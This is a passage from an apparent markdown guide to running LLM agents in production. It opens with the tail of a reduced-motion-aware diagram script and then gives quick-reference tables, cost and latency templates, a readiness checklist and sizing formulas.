          if (event.matches && root.dataset.motionState !== 'reduced') {
            stepBeforeReduce = step;
            resumeAfterReduce = playing;
          }
          pause(false);
          if (event.matches) {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'reduced';
            status.textContent = 'Reduced motion · complete static frame · playback controls unavailable';
          } else if (staticOverride || root.dataset.motionMode === 'none') {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'static';
            status.textContent = 'Static frame · complete diagram · playback controls unavailable';
          } else {
            delete root.dataset.motionState;
            if (exactStep !== null) {
              setControlsAvailable(false);
              render(exactStep, false);
              root.dataset.frame = 'step';
              root.dataset.motionState = 'test';
              status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
            } else {
              setControlsAvailable(true);
              render(stepBeforeReduce, false);
              status.textContent = `Ready · step ${step} of ${count}`;
              if (resumeAfterReduce && root.dataset.motionMode === 'reveal') {
                play(false, false);
              }
            }
            resumeAfterReduce = false;
          }
        });

        if (staticOverride) {
          document.documentElement.dataset.motion = 'static';
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = 'static';
          status.textContent = 'Static frame · complete diagram · playback controls unavailable';
        } else if (reduce.matches || root.dataset.motionMode === 'none') {
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = reduce.matches ? 'reduced' : 'static';
          status.textContent = reduce.matches
            ? 'Reduced motion · complete static frame · playback controls unavailable'
            : 'Static frame · complete diagram · playback controls unavailable';
        } else if (exactStep !== null) {
          document.documentElement.dataset.motion = 'step';
          pause(false);
          setControlsAvailable(false);
          render(exactStep, false);
          root.dataset.frame = 'step';
          root.dataset.motionState = 'test';
          status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
        } else if (root.dataset.motionMode === 'reveal') {
          setControlsAvailable(true);
          render(0, false);
          play(false, false);
        } else {
          pause(false);
          setControlsAvailable(true);
          render(0, false);
          status.textContent = `Ready · step 0 of ${count}`;
        }
        root.classList.add('motion-ready');
      });
    })();
  </script>
</body>
</html>
```

---

## 13. Quick Reference

### Infrastructure Decision Matrix

```
+-------------------+--------------------+--------------------+-------------------+
| Decision          | Small Scale        | Medium Scale       | Large Scale       |
|                   | (<1K req/day)      | (1K-100K req/day)  | (>100K req/day)   |
+-------------------+--------------------+--------------------+-------------------+
| Runtime           | Serverless         | Containers         | K8s + dedicated   |
|                   | (Lambda)           | (Cloud Run/ECS)    | GPU nodes         |
+-------------------+--------------------+--------------------+-------------------+
| State Store       | DynamoDB/SQLite    | Redis + PostgreSQL | Redis Cluster +   |
|                   |                    |                    | Aurora + S3       |
+-------------------+--------------------+--------------------+-------------------+
| Queue             | SQS                | RabbitMQ/SQS       | Kafka + SQS       |
+-------------------+--------------------+--------------------+-------------------+
| Sandbox           | Docker             | E2B / Docker       | Firecracker       |
+-------------------+--------------------+--------------------+-------------------+
| Caching           | In-memory          | Redis              | Redis Cluster +   |
|                   |                    |                    | semantic cache    |
+-------------------+--------------------+--------------------+-------------------+
| Deployment        | Direct deploy      | Blue/green         | Canary + feature  |
|                   |                    |                    | flags             |
+-------------------+--------------------+--------------------+-------------------+
| Monitoring        | CloudWatch         | Datadog/Grafana    | Custom + LLM      |
|                   |                    |                    | observability     |
+-------------------+--------------------+--------------------+-------------------+
| IaC               | CDK/SAM            | Terraform          | Terraform +       |
|                   |                    |                    | Pulumi modules    |
+-------------------+--------------------+--------------------+-------------------+
| Cost optimization | Model routing      | + Semantic cache   | + Custom models   |
|                   |                    |                    | + prompt distill  |
+-------------------+--------------------+--------------------+-------------------+
| Estimated monthly | $500-$2K           | $5K-$50K           | $50K-$500K        |
| infrastructure    |                    |                    |                   |
+-------------------+--------------------+--------------------+-------------------+
```

### Latency Budget Template

```
TARGET: <3s to first token, <15s total for 95th percentile

BUDGET ALLOCATION:
+---------------------+--------+--------+
| Component           | Target | Max    |
+---------------------+--------+--------+
| Auth + routing      | 20ms   | 50ms   |
| Request validation  | 5ms    | 10ms   |
| State loading       | 10ms   | 50ms   |
| LLM TTFT            | 300ms  | 800ms  |
| LLM full response   | 2s     | 5s     |
| Tool execution (x3) | 1.5s   | 5s     |
| Response formatting | 5ms    | 10ms   |
| State persistence   | 10ms   | 50ms   |
+---------------------+--------+--------+
| Total (1 loop)      | ~4s    | ~11s   |
| Total (2 loops)     | ~8s    | ~21s   |
+---------------------+--------+--------+
```

### Cost Estimation Template

```
MONTHLY COST ESTIMATION:

Input variables:
  - Daily active users: ________
  - Avg conversations/user/day: ________
  - Avg messages/conversation: ________
  - Avg agent steps/message: ________

Token estimation:
  - Input tokens/step: ~3,000 (system + history + tools)
  - Output tokens/step: ~500
  - Steps/message: ~3
  - Messages/day: users x convos x messages = ________

Monthly LLM cost:
  With model routing (60/30/10 split):
  - Haiku:  60% x messages x steps x (3K x $0.25/M + 500 x $1.25/M) = $_____
  - Sonnet: 30% x messages x steps x (3K x $3/M + 500 x $15/M)     = $_____
  - Opus:   10% x messages x steps x (3K x $15/M + 500 x $75/M)     = $_____
  - Total LLM: $_____

  Without routing (all Sonnet):
  - 100% x messages x steps x (3K x $3/M + 500 x $15/M) = $_____

  Savings from routing: _____%

Monthly infrastructure:
  - Compute (ECS/K8s): $_____
  - Redis: $_____
  - Database: $_____
  - Storage: $_____
  - Network: $_____
  - Total infra: $_____

TOTAL MONTHLY: LLM + Infrastructure = $_____
```

### Production Readiness Checklist

```
BEFORE GOING LIVE:

Infrastructure:
[ ] Auto-scaling configured and tested
[ ] Health checks on all services
[ ] Circuit breakers on external dependencies
[ ] Graceful shutdown handles in-progress agents
[ ] Database connection pooling configured
[ ] Redis maxmemory-policy set (allkeys-lru)
[ ] S3 lifecycle policies for cost control

Security:
[ ] API keys in secrets manager (not env vars)
[ ] Sandbox isolation for code execution
[ ] Rate limiting per user/org
[ ] Input sanitization
[ ] Network policies (least privilege)
[ ] Audit logging for all agent actions

Reliability:
[ ] Retry policies with exponential backoff
[ ] Dead letter queues for failed jobs
[ ] Timeout on every external call
[ ] Max iteration limit on agent loops
[ ] Graceful degradation (return partial results)
[ ] Chaos testing completed

Observability:
[ ] Structured logging (JSON)
[ ] Distributed tracing (request ID propagation)
[ ] Custom metrics (agent steps, tool calls, cost)
[ ] Alerting on error rate, latency, cost spikes
[ ] Dashboard for real-time operations

Cost:
[ ] Per-user cost tracking
[ ] Budget limits and alerts
[ ] Model routing configured
[ ] Caching layers deployed
[ ] Cost anomaly detection

Deployment:
[ ] CI/CD pipeline with agent eval tests
[ ] Blue/green or canary deployment configured
[ ] Rollback procedure documented and tested
[ ] Feature flags for new agent capabilities
[ ] Runbook for common incidents
```

### Key Formulas

```
CONCURRENT AGENTS = (requests/sec) x (avg_agent_duration_sec)
  Example: 100 req/s x 8s = 800 concurrent agents

WORKERS NEEDED = concurrent_agents / agents_per_worker
  Example: 800 / 20 = 40 workers

LLM COST PER REQUEST = steps x (input_tokens x input_price + output_tokens x output_price)
  Example: 3 x (3000 x $3/M + 500 x $15/M) = $0.0495

CACHE SAVINGS = hit_rate x avg_cost_per_request x daily_requests x 30
  Example: 25% x $0.05 x 100K x 30 = $37,500/month

QUEUE DRAIN TIME = queue_depth / (workers x agents_per_worker / avg_duration)
  Example: 1000 / (40 x 20 / 8) = 10 seconds
```

---

## Further Reading

- [01-AGENT-ARCHITECTURES.md](01-AGENT-ARCHITECTURES.md) -- Agent loop patterns (foundation for understanding what the infrastructure runs)
- [07-RELIABILITY-GUARDRAILS.md](07-RELIABILITY-GUARDRAILS.md) -- Error handling, retries, and safety layers
- [08-EVALUATION-OBSERVABILITY.md](08-EVALUATION-OBSERVABILITY.md) -- Monitoring and evaluating agent quality in production
- [05-MULTI-AGENT-ORCHESTRATION.md](05-MULTI-AGENT-ORCHESTRATION.md) -- Multi-agent patterns that drive infrastructure requirements
